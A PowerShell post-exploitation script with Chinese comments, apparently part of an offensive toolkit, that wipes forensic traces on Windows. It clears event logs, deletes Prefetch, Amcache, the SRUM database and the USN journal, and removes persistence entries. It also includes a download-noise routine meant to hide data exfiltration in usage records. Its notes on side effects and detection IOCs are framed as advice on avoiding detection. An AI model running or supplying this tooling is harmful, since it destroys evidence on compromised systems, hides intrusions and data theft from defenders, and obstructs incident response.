<#
.SYNOPSIS
    cleanup-win.ps1 - Windows 清场：事件日志 / Prefetch / Amcache / SRUM / USN Journal / 持久化项

.DESCRIPTION
    对应作战卡：domains/post-exp-ops/anti-forensics/ANTI-FORENSICS-MANUAL.md
      §1  事件日志整卷清除（wevtutil cl；1102/104 元事件）
      §6  Prefetch（*.pf）
      §7  Amcache（Amcache.hve）
      §8  SRUM（SRUDB.dat，DPS/WDI 独占）
      §9  USN Journal（fsutil usn deletejournal）
      §4  清除动作自身的痕迹（1102 解释不掉的矛盾）
    持久化项清理调用同目录 win-persist.ps1 -Remove。

    开关互相独立；默认只打印不执行。加 -Execute 才动手，-WhatIf 强制保持只打印。
    每一步都打印「做了什么」与「副作用」。

.PARAMETER All
    全部执行（EventLog + Prefetch + Amcache + SRUM + USN + Persist）

.PARAMETER EventLog
    wevtutil cl System / Security / Application

.PARAMETER Prefetch
    删 C:\Windows\Prefetch\*.pf

.PARAMETER Amcache
    卸载并删除 C:\Windows\AppCompat\Programs\Amcache.hve（含 .LOG1/.LOG2）

.PARAMETER SRUM
    停 DPS/WDI 后删 SRUDB.dat / .jfm / sru.log；同时打印「不删库、只做时间点轰炸」的替代方案

.PARAMETER USN
    fsutil usn deletejournal /d /n C:

.PARAMETER Persist
    调用 win-persist.ps1 -Remove -Name <Name>

.PARAMETER Name
    Persist 用的 tag，默认 wdh

.PARAMETER SrumNoise
    SRUM 替代方案落地：制造 30 分钟合法大流量噪声，把真实外传埋进背景（需 -Execute）

.PARAMETER WhatIf
    强制只打印，即使同时给了 -Execute

.PARAMETER Execute
    真执行

.EXAMPLE
    .\cleanup-win.ps1 -All -WhatIf
    .\cleanup-win.ps1 -EventLog -Prefetch -Execute
    .\cleanup-win.ps1 -USN -Execute
    .\cleanup-win.ps1 -Persist -Name wdh -Execute
#>

[CmdletBinding()]
param(
    [switch]$All,
    [switch]$EventLog,
    [switch]$Prefetch,
    [switch]$Amcache,
    [switch]$SRUM,
    [switch]$USN,
    [switch]$Persist,
    [switch]$SrumNoise,
    [switch]$WhatIf,
    [switch]$Execute,
    [string]$Name = 'wdh',
    [Alias('h')]
    [switch]$Help,

    [Parameter(ValueFromRemainingArguments = $true)]
    [string[]]$Rest
)

$ErrorActionPreference = 'Continue'

try { if ([Console]::IsOutputRedirected) { [Console]::OutputEncoding = New-Object System.Text.UTF8Encoding $false } } catch { }

function Write-Step { param([string]$m) Write-Host "[*] $m" -ForegroundColor Cyan }
function Write-Dry  { param([string]$m) Write-Host "[DRY] $m" -ForegroundColor DarkYellow }
function Write-Done { param([string]$m) Write-Host "[OK ] $m" -ForegroundColor Green }
function Write-Skip { param([string]$m) Write-Host "[--] $m" -ForegroundColor DarkGray }
function Write-Note { param([string]$m) Write-Host "[!!] $m" -ForegroundColor Yellow }
function Write-Side { param([string]$m) Write-Host ("     副作用: " + $m) -ForegroundColor Magenta }

function Show-Help {
    Write-Host @'
cleanup-win.ps1 — Windows 清场（默认只打印，-Execute 才动手）

用法:
  .\cleanup-win.ps1 [-All] [-EventLog] [-Prefetch] [-Amcache] [-SRUM] [-USN] [-Persist]
                    [-Name tag] [-SrumNoise] [-WhatIf] [-Execute] [-h|--help]

  -All        全部执行
  -EventLog   wevtutil cl System / Security / Application
  -Prefetch   删 C:\Windows\Prefetch\*.pf
  -Amcache    卸载并删 C:\Windows\AppCompat\Programs\Amcache.hve
  -SRUM       停 DPS/WDI 后删 SRUDB.dat / .jfm / sru.log（并给轰炸替代方案）
  -USN        fsutil usn deletejournal /d /n C:
  -Persist    调 win-persist.ps1 -Remove -Name <tag> 清持久化项
  -WhatIf     强制只打印（即使给了 -Execute）
  -Execute    真执行

示例:
  .\cleanup-win.ps1 -All -WhatIf
  .\cleanup-win.ps1 -EventLog -Prefetch -Execute
  .\cleanup-win.ps1 -USN -Execute
  .\cleanup-win.ps1 -Persist -Name wdh -Execute

顺序建议: 先 -Persist 清自启动 -> 再 -Prefetch/-Amcache/-SRUM/-USN -> 最后 -EventLog（把清理动作本身也压进同一次日志清除）。
'@
}

# ------------------------------ 权限与执行封装 ------------------------------
$script:IsAdmin  = $false
$script:IsSystem = $false
try {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $script:IsSystem = ($id.User.Value -eq 'S-1-5-18')
    $pr = New-Object Security.Principal.WindowsPrincipal($id)
    $script:IsAdmin = $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
} catch { }

function Get-PrivilegeLabel {
    if ($script:IsSystem) { return 'SYSTEM' }
    if ($script:IsAdmin)  { return 'Administrator(已提升)' }
    return '普通用户(未提升)'
}

$script:DryRun = ((-not $Execute) -or $WhatIf)

function Invoke-Action {
    param([string]$Display, [scriptblock]$Action)
    if ($script:DryRun) { Write-Dry $Display; return $false }
    Write-Step "EXEC  $Display"
    try { & $Action; Write-Done "OK    $Display"; return $true }
    catch { Write-Note ("FAIL  " + $Display + "  -> " + $_.Exception.Message); return $false }
}

function Assert-Admin {
    param([string]$Why)
    if ($script:IsAdmin -or $script:IsSystem) { return $true }
    Write-Note ("需要管理员/SYSTEM：$Why ；当前=" + (Get-PrivilegeLabel) + " —— 跳过。")
    return $false
}

# ═════════════════════════════ 1. 事件日志 ═════════════════════════════
# 卡 §1.1：wevtutil cl <log>
#   每清一卷生成一条元事件：Security -> 1102（含 SubjectUserName/SubjectDomainName/SubjectLogonId）
#                            System / Application -> 104
#   .evtx 清后重建，EventRecordID 从 1 重新计数 -> SIEM 侧看到"记录号回绕"，这条规则往往比 1102 更早命中。
#   1102 无法避免：它是"日志被清"这件事的必然产物，删它就是再生成一条。
function Invoke-CleanEventLog {
    Write-Step '=== 事件日志：wevtutil cl System / Security / Application ==='
    if (-not (Assert-Admin 'wevtutil cl Security')) { return }

    $logs = @('System','Security','Application')
    foreach ($lg in $logs) {
        $before = '?'
        try {
            $gli = & wevtutil.exe gli $lg 2>$null
            if ($gli) { $cnt = ($gli | Select-String 'numberOfLogRecords').ToString(); $before = $cnt.Trim() }
        } catch { }

        Invoke-Action ("wevtutil cl $lg   （当前 $before）") {
            & wevtutil.exe cl $lg | Out-Null
            if ($LASTEXITCODE -ne 0) { throw ("wevtutil 退出码 " + $LASTEXITCODE) }
        } | Out-Null
    }

    Write-Note '必须写进报告的副作用：'
    Write-Side 'Security 每清一次生成 1102（点名字段：SubjectUserName / SubjectDomainName / SubjectLogonId / Channel / BackupPath）。'
    Write-Side 'System、Application 每清一次生成 104。'
    Write-Side '所有清过的 .evtx 长度归零重建，EventRecordID 从 1 开始 -> "记录号回绕"是比 1102 更早触发的 SOC 规则。'
    Write-Side '1102 里的 SubjectLogonId 指向清除者会话；如果顺手清掉该会话的 4624，1102 就指向一个"不存在的登录"，比不清更硬。'
    Write-Side '本脚本自身会留下：4688/4104（若开脚本块日志）里出现 wevtutil cl 命令行 —— 清完 Security/PowerShell 日志能抹掉，但 1102 留下。'
}

# ═════════════════════════════ 2. Prefetch ═════════════════════════════
# 卡 §6：C:\Windows\Prefetch\*.pf（每 PE 一个，文件名 <EXE名大写>-<8位路径哈希>.pf）
#   目录默认只有 SYSTEM 有写权限 -> 管理员删不掉时用 psexec -s -i -d cmd.exe /c "del /f /q ..."
#   删除后 Layout.ini 变空、目录 $SI 时间刷新；$MFT 里残留 <EXE名>-<哈希>.pf 文件名仍可读。
function Invoke-CleanPrefetch {
    Write-Step '=== Prefetch：C:\Windows\Prefetch\*.pf ==='
    if (-not (Assert-Admin '删 C:\Windows\Prefetch\*.pf')) { return }

    $dir = Join-Path $env:SystemRoot 'Prefetch'
    if (-not (Test-Path $dir)) { Write-Skip "$dir 不存在（可能已禁用 Prefetch）"; return }

    $pf = @(Get-ChildItem -Path $dir -Filter *.pf -File -ErrorAction SilentlyContinue)
    Write-Step ("当前 .pf 数量 = " + $pf.Count)

    if ($script:DryRun) {
        Write-Dry ('Remove-Item ' + $dir + '\*.pf -Force')
        Write-Dry ('可选：Remove-Item ' + $dir + '\ReadyBoot\*.fx,' + $dir + '\Layout.ini -Force')
        Write-Dry '若被拒（目录 ACL 只给 SYSTEM）：psexec -s -i -d cmd.exe /c "del /f /q C:\Windows\Prefetch\*.pf"'
    } else {
        $fail = 0
        foreach ($f in $pf) {
            try { Remove-Item $f.FullName -Force -ErrorAction Stop }
            catch { $fail++ }
        }
        if ($fail -eq 0) { Write-Done ("已删 " + $pf.Count + " 个 .pf") }
        else { Write-Note ("有 " + $fail + " 个删不掉 —— 目录 ACL 只给 SYSTEM，改用：psexec -s -i -d cmd.exe /c ""del /f /q C:\Windows\Prefetch\*.pf""") }
    }

    Write-Note '副作用：'
    Write-Side 'Layout.ini 变空 -> 磁盘碎片整理/启动优化重新学习；Prefetch 目录 $SI 时间刷新 + 目录项全部重写。'
    Write-Side '$MFT 里残留被删文件名 <EXE名>-<哈希>.pf —— 删了 .pf 也删不掉"程序名"，这是最容易翻车的一点。'
    Write-Side 'unallocated 里 4KB 页可能完整残留（WinPrefetchView / PECmd 可捞回执行次数与最后执行时间）。'
    Write-Side '禁用而非删除更彻底但更醒目（EnablePrefetcher=0 留注册表痕迹，且与"历史一直有 Prefetch"对比即暴露）：'
    Write-Side '  reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management\PrefetchParameters" /v EnablePrefetcher /t REG_DWORD /d 0 /f'
}

# ═════════════════════════════ 3. Amcache ═════════════════════════════
# 卡 §7.1：C:\Windows\AppCompat\Programs\Amcache.hve（独立 hive，含 InventoryApplicationFile）
#   在线清理必须先把 hive 从注册表卸载（reg unload HKLM\Amcache），否则文件被独占。
#   只 reg delete 键不收缩 hive -> 旧数据留在 slack（未分配页），hivex 可直接读。
#   .LOG1/.LOG2 事务日志不删 -> 常规取证可重放出被删键。
function Invoke-CleanAmcache {
    Write-Step '=== Amcache：C:\Windows\AppCompat\Programs\Amcache.hve ==='
    if (-not (Assert-Admin '卸载/删除 Amcache.hve')) { return }

    $dir  = Join-Path $env:SystemRoot 'AppCompat\Programs'
    $hive = Join-Path $dir 'Amcache.hve'
    if (-not (Test-Path $hive)) { Write-Skip "$hive 不存在"; return }

    $size = 0
    try { $size = (Get-Item $hive).Length } catch { }
    Write-Step ("当前 Amcache.hve 大小 = " + [math]::Round($size/1KB,1) + " KB")

    # 1) 若已挂载则卸载
    $loaded = $false
    try { & reg.exe query 'HKLM\Amcache' 2>$null | Out-Null; $loaded = ($LASTEXITCODE -eq 0) } catch { }
    if ($loaded) {
        Invoke-Action 'reg unload HKLM\Amcache' { & reg.exe unload 'HKLM\Amcache' | Out-Null } | Out-Null
    } else {
        Write-Skip 'HKLM\Amcache 未挂载，无需 unload'
    }

    # 2) 备份 + 删除 hive 与事务日志
    $bak = Join-Path $env:TEMP ('Amcache.bak.' + (Get-Date -Format 'yyyyMMddHHmmss'))
    Invoke-Action ('Copy-Item ' + $hive + ' -> ' + $bak) { Copy-Item $hive $bak -Force } | Out-Null

    $targets = @($hive, ($hive + '.LOG1'), ($hive + '.LOG2'))
    $locked  = @()
    foreach ($t in $targets) {
        if (-not (Test-Path $t)) { continue }
        if ($script:DryRun) { Write-Dry ('Remove-Item ' + $t + ' -Force'); continue }
        try {
            Remove-Item $t -Force -ErrorAction Stop
            Write-Done ('已删 ' + $t)
        } catch {
            $locked += $t
            Write-Note ('被独占，转重启删除：' + $t)
        }
    }

    if ($locked.Count -gt 0 -and -not $script:DryRun) {
        Invoke-Action 'PendingFileRenameOperations 登记重启删除' {
            $key = 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager'
            $cur = @()
            try { $cur = @((Get-ItemProperty -Path $key -Name PendingFileRenameOperations -ErrorAction Stop).PendingFileRenameOperations) } catch { }
            foreach ($t in $locked) { $cur += @(('\??\' + $t), '') }
            Set-ItemProperty -Path $key -Name PendingFileRenameOperations -Value $cur -Type MultiString
        } | Out-Null
    }

    Write-Note '副作用：'
    Write-Side '部分安装器/兼容性评估首次运行变慢；Programs 目录被重建 -> 目录时间戳暴露"刚刚被动过"。'
    Write-Side '只 reg delete 键不收缩 hive：旧数据留在 slack，Registry Explorer / hivex 能读出被删键名。'
    Write-Side '.LOG1/.LOG2 未删 = 事务日志能把被删键重放回来（本脚本已一并删）。'
    Write-Side '整文件删除 -> 从 unallocated carve 签名 regf 的 .hve，或从卷影读旧版本，仍可能恢复。'
    Write-Side 'ShimCache（SYSTEM hive 里的 AppCompatCache）是另一套，本开关不动它。'
}

# ═════════════════════════════ 4. SRUM ═════════════════════════════
# 卡 §8：C:\Windows\System32\sru\SRUDB.dat（ESE 库）+ SRUDB.jfm + sru.log
#   必须停 DPS / WdiServiceHost / WdiSystemHost，否则文件被独占。
#   难度（先想清楚再动手）：
#     - 删除会在 $MFT 留"删除+新建"两条记录，$UsnJrnl 有 FILE_DELETE + FILE_CREATE，时间精确到秒；
#     - ESE 固定 4KB/8KB 页，删除后短时间内 unallocated 里相当完整，carve 成功率高；
#     - 事务日志不删 -> 常规取证可重放；
#     - 删完系统重建空库，sru 目录 $SI 时间刷新本身就是强 IOC；
#     - 60 天按小时聚合的数据一删全丢 —— 但"全丢"这件事本身就是异常信号。
function Invoke-CleanSrum {
    Write-Step '=== SRUM：SRUDB.dat（难度高，先读说明）==='
    if (-not (Assert-Admin '停 DPS 并删 SRUDB.dat')) { return }

    $dir = Join-Path $env:SystemRoot 'System32\sru'
    if (-not (Test-Path $dir)) { Write-Skip "$dir 不存在（系统过旧或已裁剪）"; return }

    $files = @(Get-ChildItem -Path $dir -File -ErrorAction SilentlyContinue)
    Write-Step ("sru 目录内容: " + (($files | ForEach-Object { $_.Name }) -join ', '))

    $svcs = @('DPS','WdiServiceHost','WdiSystemHost')
    foreach ($s in $svcs) {
        Invoke-Action ("Stop-Service $s -Force") {
            Stop-Service -Name $s -Force -ErrorAction Stop
        } | Out-Null
    }

    $bakDir = Join-Path $env:TEMP ('sru-bak-' + (Get-Date -Format 'yyyyMMddHHmmss'))
    Invoke-Action ('备份 sru -> ' + $bakDir) {
        New-Item -ItemType Directory -Path $bakDir -Force | Out-Null
        Copy-Item (Join-Path $dir '*') $bakDir -Force -ErrorAction SilentlyContinue
    } | Out-Null

    foreach ($n in @('SRUDB.dat','SRUDB.jfm','sru.log')) {
        $t = Join-Path $dir $n
        if (-not (Test-Path $t)) { continue }
        if ($script:DryRun) { Write-Dry ('del /f /q ' + $t) }
        else {
            try { Remove-Item $t -Force -ErrorAction Stop; Write-Done ('已删 ' + $t) }
            catch { Write-Note ('删不掉（仍被独占）：' + $t + ' —— 重启后再删，或 sc stop DPS 后重试') }
        }
    }

    foreach ($s in @('DPS','WdiServiceHost','WdiSystemHost')) {
        Invoke-Action ("Start-Service $s") { Start-Service -Name $s -ErrorAction SilentlyContinue } | Out-Null
    }

    Write-Note '副作用：'
    Write-Side '停 DPS 连带停诊断策略、部分故障排查、Get-Counter 的部分数据源、设置里的磁盘用量统计（会失准）。'
    Write-Side 'System32\sru 与 SRUDB.dat 在 $MFT 里留"删除+新建"，$UsnJrnl 有 FILE_DELETE/FILE_CREATE，时间精确到秒。'
    Write-Side 'ESE 页在 unallocated 里相当完整，srum-dump/esedbexport 可读片段；写入量越大成功率越低。'
    Write-Side '删除动作本身常规取证即可恢复（$MFT + $UsnJrnl）。'

    Write-Note '替代方案 A（推荐先用这个）：不删库，只做时间点轰炸 —— 把真实外传流量埋进合法大流量噪声'
    Write-Host @'
      # 在真实动作之前跑，制造 30 分钟合法大流量（NetworkUsages 的 60 天/小时桶被噪声填满）
      $sw=[Diagnostics.Stopwatch]::StartNew()
      1..20 | ForEach-Object {
        Invoke-WebRequest -Uri "https://speed.cloudflare.com/__down?bytes=52428800" -OutFile "$env:TEMP\n$_.bin" -UseBasicParsing
      }
      $sw.Elapsed
      Remove-Item "$env:TEMP\n*.bin" -Force
'@ -ForegroundColor DarkGray
    if ($SrumNoise) {
        Invoke-Action '时间点轰炸：20 x 50MB 合法下载' {
            $sw = [Diagnostics.Stopwatch]::StartNew()
            1..20 | ForEach-Object {
                Invoke-WebRequest -Uri 'https://speed.cloudflare.com/__down?bytes=52428800' -OutFile (Join-Path $env:TEMP ("n$_.bin")) -UseBasicParsing
            }
            Write-Step ('耗时 ' + $sw.Elapsed)
            Remove-Item (Join-Path $env:TEMP 'n*.bin') -Force -ErrorAction SilentlyContinue
        } | Out-Null
    }
    Write-Note '替代方案 B（代价大于收益）：改系统时间让记录落错桶 —— 与 SIEM 接收时间、DC 侧 Kerberos 5 分钟容差硬矛盾。'
    Write-Note '替代方案 C：走不落 SRUM 的协议栈 —— 内核直连/原始 socket 基本做不到；DNS 隧道同样计入 NetworkUsages。'
}

# ═════════════════════════════ 5. USN Journal ═════════════════════════════
# 卡 §9：$Extend\$UsnJrnl:$J，fsutil usn deletejournal /d /n C:
#   $Max 保存"曾达到的最大 USN"，deletejournal 会重置它 -> $Max 归零 + 新 Journal ID = "journal 被重建"的铁证。
function Invoke-CleanUsn {
    Write-Step '=== USN Journal：fsutil usn deletejournal /d /n C: ==='
    if (-not (Assert-Admin 'fsutil usn deletejournal')) { return }

    $vol = 'C:'
    if (-not $script:DryRun) {
        $before = & fsutil.exe usn queryjournal $vol 2>$null
        Write-Step '删除前状态：'
        $before | ForEach-Object { Write-Host ('     ' + $_) -ForegroundColor DarkGray }
    } else {
        Write-Dry ('fsutil usn queryjournal ' + $vol)
    }

    Invoke-Action ('fsutil usn deletejournal /d /n ' + $vol) {
        & fsutil.exe usn deletejournal /d /n $vol | Out-Null
        if ($LASTEXITCODE -ne 0) { throw ('fsutil 退出码 ' + $LASTEXITCODE) }
    } | Out-Null

    if (-not $script:DryRun) {
        Write-Step '删除后状态（Max Usn 变小 / Journal ID 变新 = 重建痕迹）：'
        (& fsutil.exe usn queryjournal $vol 2>$null) | ForEach-Object { Write-Host ('     ' + $_) -ForegroundColor DarkGray }
    }

    Write-Note '副作用：'
    Write-Side 'VSS/Windows Backup/WSB：依赖 USN 差异跟踪，journal 删后新快照可能失败（0x8004230F / 0x8004231F），已有快照差异链断裂。'
    Write-Side 'Windows Search 增量失效 -> 全盘重建索引（CPU/IO 尖峰可观测）。'
    Write-Side 'DFS-R：journal 不存在时直接停止复制并报 4012/5002 —— 域环境里等于自报。'
    Write-Side 'Dedup / SCCM 客户端 / OneDrive 同步 / Veeam 等备份代理全部依赖 USN。'
    Write-Side '$Max 归零是"journal 被重建"的铁证：一台跑了三年的机器 journal 只有 20MB 且起点是今天 = 教科书级 IOC。'
    Write-Side '旧 4KB 块仍在未分配簇，MFTECmd --usn / usn-carve / NTFS Log Tracker 可捞回大量 FILE_CREATE/DELETE。'
}

# ═════════════════════════════ 6. 持久化项 ═════════════════════════════
function Invoke-CleanPersist {
    Write-Step ("=== 持久化项：win-persist.ps1 -Remove -Name " + $Name + " ===")
    $wp = Join-Path $PSScriptRoot 'win-persist.ps1'
    if (-not (Test-Path $wp)) { Write-Note ("找不到 " + $wp + " —— 与 cleanup-win.ps1 放同一目录"); return }

    if ($script:DryRun) {
        Write-Dry ('powershell -NoProfile -ExecutionPolicy Bypass -File "' + $wp + '" -Remove -Name ' + $Name + ' -Execute')
        Write-Dry ('清理后自检：powershell -File "' + $wp + '" -List -Name ' + $Name)
    } else {
        & powershell.exe -NoProfile -ExecutionPolicy Bypass -File $wp -Remove -Name $Name -Execute
        Write-Done '持久化项清理完成（细节见上面 win-persist 输出）'
    }
    Write-Note '副作用：删服务会写 System 7045/7036 与 Security 4697；删计划任务写 4699/4700 与 TaskScheduler 106；删 WMI 订阅刷 OBJECTS.DATA mtime。'
}

# ═════════════════════════════ 主流程 ═════════════════════════════
if ($Help -or ($Rest -contains '--help') -or ($Rest -contains '/?')) { Show-Help; return }

if (-not ($All -or $EventLog -or $Prefetch -or $Amcache -or $SRUM -or $USN -or $Persist)) {
    Show-Help
    return
}

if ($All) { $EventLog = $true; $Prefetch = $true; $Amcache = $true; $SRUM = $true; $USN = $true; $Persist = $true }

Write-Host ('== cleanup-win ==  权限=' + (Get-PrivilegeLabel) + '  模式=' + $(if ($script:DryRun) { 'DRY-RUN（-Execute 才动手）' } else { 'EXECUTE' })) -ForegroundColor Cyan
if ($WhatIf -and $Execute) { Write-Note '-WhatIf 优先：已强制改为只打印。' }

$steps = @()
if ($Persist)  { $steps += 'Persist' }
if ($Prefetch) { $steps += 'Prefetch' }
if ($Amcache)  { $steps += 'Amcache' }
if ($SRUM)     { $steps += 'SRUM' }
if ($USN)      { $steps += 'USN' }
if ($EventLog) { $steps += 'EventLog' }
Write-Step ('执行顺序：' + ($steps -join ' -> '))

if ($Persist)  { Invoke-CleanPersist }
if ($Prefetch) { Invoke-CleanPrefetch }
if ($Amcache)  { Invoke-CleanAmcache }
if ($SRUM)     { Invoke-CleanSrum }
if ($USN)      { Invoke-CleanUsn }
if ($EventLog) { Invoke-CleanEventLog }

Write-Host '== 收尾 ==' -ForegroundColor Cyan
Write-Note '本次清理自身的痕迹：'
Write-Side 'Security 1102 / System 104 已生成（清日志不可避免），EventRecordID 回绕可见。'
Write-Side '本脚本命令行会出现在 4688 与（若开启）PowerShell 4104 里；清理动作都在 -EventLog 之前完成，最后一次清日志可覆盖前序痕迹，但 1102 仍在。'
Write-Side '若同时改了审核策略（4719）+ 清日志（1102）+ 改日志上限（配置差异）-> 三条独立证据构成"主动反取证"，任何叙述都压不住。'
if ($script:DryRun) { Write-Note '本次为 dry-run，未做任何删除。' }
